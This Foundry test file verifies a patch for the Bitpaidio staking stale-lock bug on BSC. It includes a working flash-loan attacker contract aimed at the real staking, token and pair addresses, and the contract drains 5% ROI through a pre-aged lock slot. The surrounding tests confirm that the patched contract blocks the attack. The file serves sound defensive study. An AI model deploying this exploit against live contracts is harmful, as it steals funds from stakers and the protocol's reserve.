// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Bitpaidio staking stale-lock bug (May 2023, BSC).
//
// The fix (patch/fix.diff): Lock_Token's reinvest branch no longer copies the stored
// start_time / end_time. A top-up sets start_time = block.timestamp and
// end_time = block.timestamp + the plan length (180 / 270 / 365 days). The patched
// runtime in patch/runtime/<address>.hex is that source compiled with the on-chain
// contract's compiler settings and etched over Staking; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-05-Bitpaidio_exp -vv

interface IStaking {
    function Lock_Token(uint256 plan, uint256 _amount) external;
    function withdraw(uint256 _plan) external;
    function sixMonth(address) external view returns (address user_address, uint256 amount, uint256 start_time, uint256 end_time, uint256 reinvest);
    function nineMonth(address) external view returns (address user_address, uint256 amount, uint256 start_time, uint256 end_time, uint256 reinvest);
    function twelveMonth(address) external view returns (address user_address, uint256 amount, uint256 start_time, uint256 end_time, uint256 reinvest);
}

IStaking constant STAKING = IStaking(0x9D6d817ea5d4A69fF4C4509bea8F9b2534Cec108);
IERC20 constant BTP = IERC20(0x40F75eD09c7Bc89Bf596cE0fF6FB2ff8D02aC019);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0x858DE6F832c9b92E2EA5C18582551ccd6add0295);

/// The DeFiHackLabs attack from test/Bitpaidio_exp.sol, moved into its own contract
/// so it can run against both versions.
contract BitpaidioAttacker {
    uint256 constant flashAmount = 219_349 * 1e18;

    function prime() external {
        STAKING.Lock_Token(1, 0);
    }

    function run() external {
        PAIR.swap(flashAmount, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        BTP.approve(address(STAKING), type(uint256).max);
        STAKING.Lock_Token(1, BTP.balanceOf(address(this)));
        STAKING.withdraw(1);
        BTP.transfer(msg.sender, flashAmount * 10_000 / 9975 + 1000);
    }
}

contract BitpaidioPatchTest is Test {
    uint256 constant FLASH = 219_349 * 1e18;
    string constant PATCHED_RUNTIME = "patch/runtime/0x9d6d817ea5d4a69ff4c4509bea8f9b2534cec108.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_176_675);
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(STAKING), code);
    }

    function _roi(uint256 amount) internal pure returns (uint256) {
        return amount * 5 / 100;
    }

    /// Control: the unpatched contract pays principal + 5% on a flash-loaned deposit
    /// into a pre-aged plan-1 slot.
    function test_vulnerable_instantRoi() public {
        uint256 stakingBefore = BTP.balanceOf(address(STAKING));
        BitpaidioAttacker attacker = new BitpaidioAttacker();
        attacker.prime();
        vm.warp(block.timestamp + 6 * 30 * 24 * 60 * 60 + 1000);
        attacker.run();

        uint256 profit = BTP.balanceOf(address(attacker));
        uint256 repay = FLASH * 10_000 / 9975 + 1000;
        uint256 expectedProfit = FLASH + _roi(FLASH) - repay;
        emit log_named_decimal_uint("vulnerable: attacker BTP", profit, 18);
        emit log_named_decimal_uint("vulnerable: Staking lost", stakingBefore - BTP.balanceOf(address(STAKING)), 18);
        assertEq(profit, expectedProfit, "vulnerable profit");
        assertGt(profit, 10_000 ether, "vulnerable attack should profit");
        assertEq(stakingBefore - BTP.balanceOf(address(STAKING)), _roi(FLASH), "ROI drained from Staking");
    }

    /// The same attack against the patched contract reverts, and Staking's BTP is unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BitpaidioAttacker attacker = new BitpaidioAttacker();
        attacker.prime();
        vm.warp(block.timestamp + 6 * 30 * 24 * 60 * 60 + 1000);

        uint256 stakingBefore = BTP.balanceOf(address(STAKING));
        vm.expectRevert(bytes("You cant unstake now"));
        attacker.run();

        (, uint256 amount,,,) = STAKING.sixMonth(address(attacker));
        emit log_named_decimal_uint("patched: attacker BTP", BTP.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: Staking BTP", BTP.balanceOf(address(STAKING)), 18);
        assertEq(BTP.balanceOf(address(attacker)), 0, "attacker must not be paid");
        assertEq(BTP.balanceOf(address(STAKING)), stakingBefore, "Staking reserve unchanged");
        assertEq(amount, 0, "the flash-loaned deposit rolled back");
    }

    /// Honest deposits still lock for the full term, a top-up restarts that term, and
    /// withdraw pays principal + the plan's ROI once the new end_time is reached.
    function test_patched_topUpLocksFullTerm() public {
        _applyPatch();
        // The anvil dump only captured slots the exploit read. Plan1_Roi (slot 3) is in
        // it and is 5. Plan2_Roi (slot 4) and Plan3_Roi (slot 5) are not, so they read
        // as 0 here. No function writes them; eth_getStorageAt on BSC still returns the
        // constructor values 10 and 20, and slot 3 in the dump is already 5.
        vm.store(address(STAKING), bytes32(uint256(4)), bytes32(uint256(10)));
        vm.store(address(STAKING), bytes32(uint256(5)), bytes32(uint256(20)));
        _assertPlan(1, 180 days, 5);
        _assertPlan(2, 270 days, 10);
        _assertPlan(3, 365 days, 20);
    }

    function _assertPlan(uint256 plan, uint256 duration, uint256 roiPct) internal {
        address user = makeAddr(string.concat("staker", vm.toString(plan)));
        uint256 amount = 1_000 ether;
        deal(address(BTP), user, amount);

        vm.startPrank(user);
        BTP.approve(address(STAKING), type(uint256).max);

        uint256 t0 = block.timestamp;
        STAKING.Lock_Token(plan, amount);
        (uint256 locked, uint256 startTime, uint256 endTime) = _lock(plan, user);
        assertEq(locked, amount, "deposited");
        assertEq(startTime, t0, "fresh start");
        assertEq(endTime, t0 + duration, "fresh end");

        vm.expectRevert(bytes("You cant unstake now"));
        STAKING.withdraw(plan);

        vm.warp(t0 + duration / 2);
        deal(address(BTP), user, amount);
        STAKING.Lock_Token(plan, amount);
        (locked, startTime, endTime) = _lock(plan, user);
        assertEq(locked, amount * 2, "topped up");
        assertEq(startTime, block.timestamp, "top-up restarts start");
        assertEq(endTime, block.timestamp + duration, "top-up restarts end");

        vm.warp(t0 + duration);
        vm.expectRevert(bytes("You cant unstake now"));
        STAKING.withdraw(plan);

        vm.warp(endTime);
        uint256 stakingBefore = BTP.balanceOf(address(STAKING));
        STAKING.withdraw(plan);
        uint256 payout = amount * 2 * (100 + roiPct) / 100;
        assertEq(BTP.balanceOf(user), payout, "principal + ROI");
        assertEq(stakingBefore - BTP.balanceOf(address(STAKING)), payout, "paid from the reserve");
        vm.stopPrank();
    }

    function _lock(uint256 plan, address user) internal view returns (uint256 amount, uint256 startTime, uint256 endTime) {
        if (plan == 1) (, amount, startTime, endTime,) = STAKING.sixMonth(user);
        else if (plan == 2) (, amount, startTime, endTime,) = STAKING.nineMonth(user);
        else (, amount, startTime, endTime,) = STAKING.twelveMonth(user);
    }
}
